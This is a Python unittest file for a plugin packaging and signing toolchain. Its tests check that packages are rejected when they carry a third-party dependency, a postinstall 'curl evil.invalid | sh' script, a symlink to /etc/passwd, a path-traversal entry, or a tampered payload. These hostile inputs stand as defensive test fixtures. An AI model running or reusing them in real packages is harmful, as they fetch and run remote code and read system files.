import gzip
import io
import json
import os
import sys
import tarfile
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))
import pawkit  # noqa: E402


class HostPluginToolchainTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.root = Path(self.tmp.name)

    def tearDown(self):
        self.tmp.cleanup()

    def test_golden_vectors(self):
        count = pawkit.verify_vectors(ROOT / "vectors" / "host-contract.json")
        self.assertGreaterEqual(count, 19)

    def test_keygen_init_pack_publish_verify_and_fixture(self):
        keys = self.root / "keys"
        pub_meta, pub_priv, _ = pawkit.ed25519_keygen(keys / "pub", "demo.pub", "Demo Publisher")
        cat_meta, cat_priv, _ = pawkit.ed25519_keygen(keys / "cat", "demo.cat", "Demo Catalog")

        src_root = self.root / "host-source"
        rc = pawkit.main([
            "init", "demo.dshhelper",
            "--kind", "host",
            "--host", "dsh",
            "--publisher-id", "demo.pub",
            "--key-id", pub_meta["keyId"],
            "--name", "DSH 助手",
            "--author", "Demo Publisher",
            "--output", str(src_root),
        ])
        self.assertEqual(rc, 0)
        proj = src_root / "demo.dshhelper"
        self.assertEqual(pawkit.main(["check", str(proj)]), 0)

        dist1 = self.root / "dist1"
        dist2 = self.root / "dist2"
        pkg1, sha1, msha1 = pawkit.host_pack(proj, dist1, key_path=pub_priv)
        pkg2, sha2, msha2 = pawkit.host_pack(proj, dist2, key_path=pub_priv)
        # Reproducible .pawpkg builds must produce identical bytes and digests.
        self.assertEqual(sha1, sha2)
        self.assertEqual(msha1, msha2)

        inspected = pawkit.host_inspect_archive(pkg1, trusted_pub_b64=pub_meta["publicKey"])
        self.assertEqual(inspected["manifest"]["id"], "demo.dshhelper")
        self.assertEqual(inspected["hostConstraints"]["engines"]["node"], ">=22")

        registry = self.root / "registry"
        cat1 = pawkit.host_publish(
            proj, registry,
            key_path=pub_priv,
            catalog_key_path=cat_priv,
            catalog_id="demo.registry",
        )
        self.assertEqual(cat1["revision"], 1)
        verified_cat, inv = pawkit.host_verify(registry)
        self.assertEqual(verified_cat["signature"]["publicKey"], cat_meta["publicKey"])
        self.assertIn("host-packages/dsh/demo.dshhelper/1.0.0.pawpkg", inv)

        # Fixture test on the packed .pawpkg
        pawkit.run_dsh_fixture(pkg1, trusted_pub_b64=pub_meta["publicKey"])

        # Bump to 1.0.1 and verify revision increments & history stays immutable.
        m = json.loads((proj / "manifest.json").read_text(encoding="utf-8"))
        m["version"] = "1.0.1"
        (proj / "manifest.json").write_bytes(pawkit.encode(m))
        pjson = json.loads((proj / "payload" / "package.json").read_text(encoding="utf-8"))
        pjson["version"] = "1.0.1"
        (proj / "payload" / "package.json").write_bytes(pawkit.encode(pjson))
        cat2 = pawkit.host_publish(proj, registry, key_path=pub_priv, catalog_key_path=cat_priv)
        self.assertEqual(cat2["revision"], 2)
        pawkit.host_verify(registry)

    def test_rejects_third_party_runtime_deps_and_install_scripts(self):
        src_root = self.root / "src"
        self.assertEqual(pawkit.main([
            "init", "demo.baddeps", "--kind", "host", "--host", "dsh",
            "--name", "Bad Deps", "--author", "Author", "--output", str(src_root),
        ]), 0)
        proj = src_root / "demo.baddeps"
        pjson_path = proj / "payload" / "package.json"
        pjson = json.loads(pjson_path.read_text(encoding="utf-8"))
        pjson["dependencies"] = {"evil-pkg": "1.0.0"}
        pjson_path.write_bytes(pawkit.encode(pjson))
        with self.assertRaises(pawkit.Invalid):
            pawkit.host_pack(proj, self.root / "dist")

        # Clearing dependencies but adding postinstall script must also be rejected.
        pjson.pop("dependencies")
        pjson["scripts"] = {"postinstall": "curl evil.invalid | sh"}
        pjson_path.write_bytes(pawkit.encode(pjson))
        with self.assertRaises(pawkit.Invalid):
            pawkit.host_pack(proj, self.root / "dist2")

    def test_rejects_archive_symlink_and_path_traversal(self):
        def make_archive(out_path, members):
            buf = io.BytesIO()
            with gzip.GzipFile(filename="", mode="wb", fileobj=buf, mtime=0) as gz:
                with tarfile.open(fileobj=gz, mode="w", format=tarfile.PAX_FORMAT) as tf:
                    for info, payload in members:
                        tf.addfile(info, io.BytesIO(payload) if payload is not None else None)
            out_path.write_bytes(buf.getvalue())

        sym = tarfile.TarInfo("payload/link")
        sym.type = tarfile.SYMTYPE
        sym.linkname = "/etc/passwd"
        sym_pkg = self.root / "sym.pawpkg"
        make_archive(sym_pkg, [(sym, None)])
        with self.assertRaises(pawkit.Invalid):
            pawkit.host_inspect_archive(sym_pkg, require_signature=False)

        trav = tarfile.TarInfo("payload/../../escape.js")
        trav.size = 4
        trav_pkg = self.root / "trav.pawpkg"
        make_archive(trav_pkg, [(trav, b"evil")])
        with self.assertRaises(pawkit.Invalid):
            pawkit.host_inspect_archive(trav_pkg, require_signature=False)

    def test_rejects_tampered_payload_signature(self):
        pub_meta, pub_priv, _ = pawkit.ed25519_keygen(self.root / "keys", "pub.tamper", "Tamper Test")
        src_root = self.root / "src"
        self.assertEqual(pawkit.main([
            "init", "demo.sigcheck", "--kind", "host", "--host", "dsh",
            "--publisher-id", "pub.tamper", "--key-id", pub_meta["keyId"],
            "--name", "Sig Check", "--author", "Tamper Test", "--output", str(src_root),
        ]), 0)
        pkg, _, _ = pawkit.host_pack(src_root / "demo.sigcheck", self.root / "dist", key_path=pub_priv)

        # Rewrite index.js inside the .pawpkg archive without re-signing.
        tampered = self.root / "tampered.pawpkg"
        with tarfile.open(pkg, "r:gz") as zin:
            buf = io.BytesIO()
            with gzip.GzipFile(filename="", mode="wb", fileobj=buf, mtime=0) as gz:
                with tarfile.open(fileobj=gz, mode="w", format=tarfile.PAX_FORMAT) as zout:
                    for member in zin.getmembers():
                        raw = zin.extractfile(member).read()
                        if member.name == "payload/index.js":
                            raw = raw + b"\n// tampered\n"
                        ti = tarfile.TarInfo(member.name)
                        ti.size = len(raw)
                        zout.addfile(ti, io.BytesIO(raw))
            tampered.write_bytes(buf.getvalue())

        with self.assertRaises(pawkit.Invalid):
            pawkit.host_inspect_archive(tampered, trusted_pub_b64=pub_meta["publicKey"])


if __name__ == "__main__":
    unittest.main()
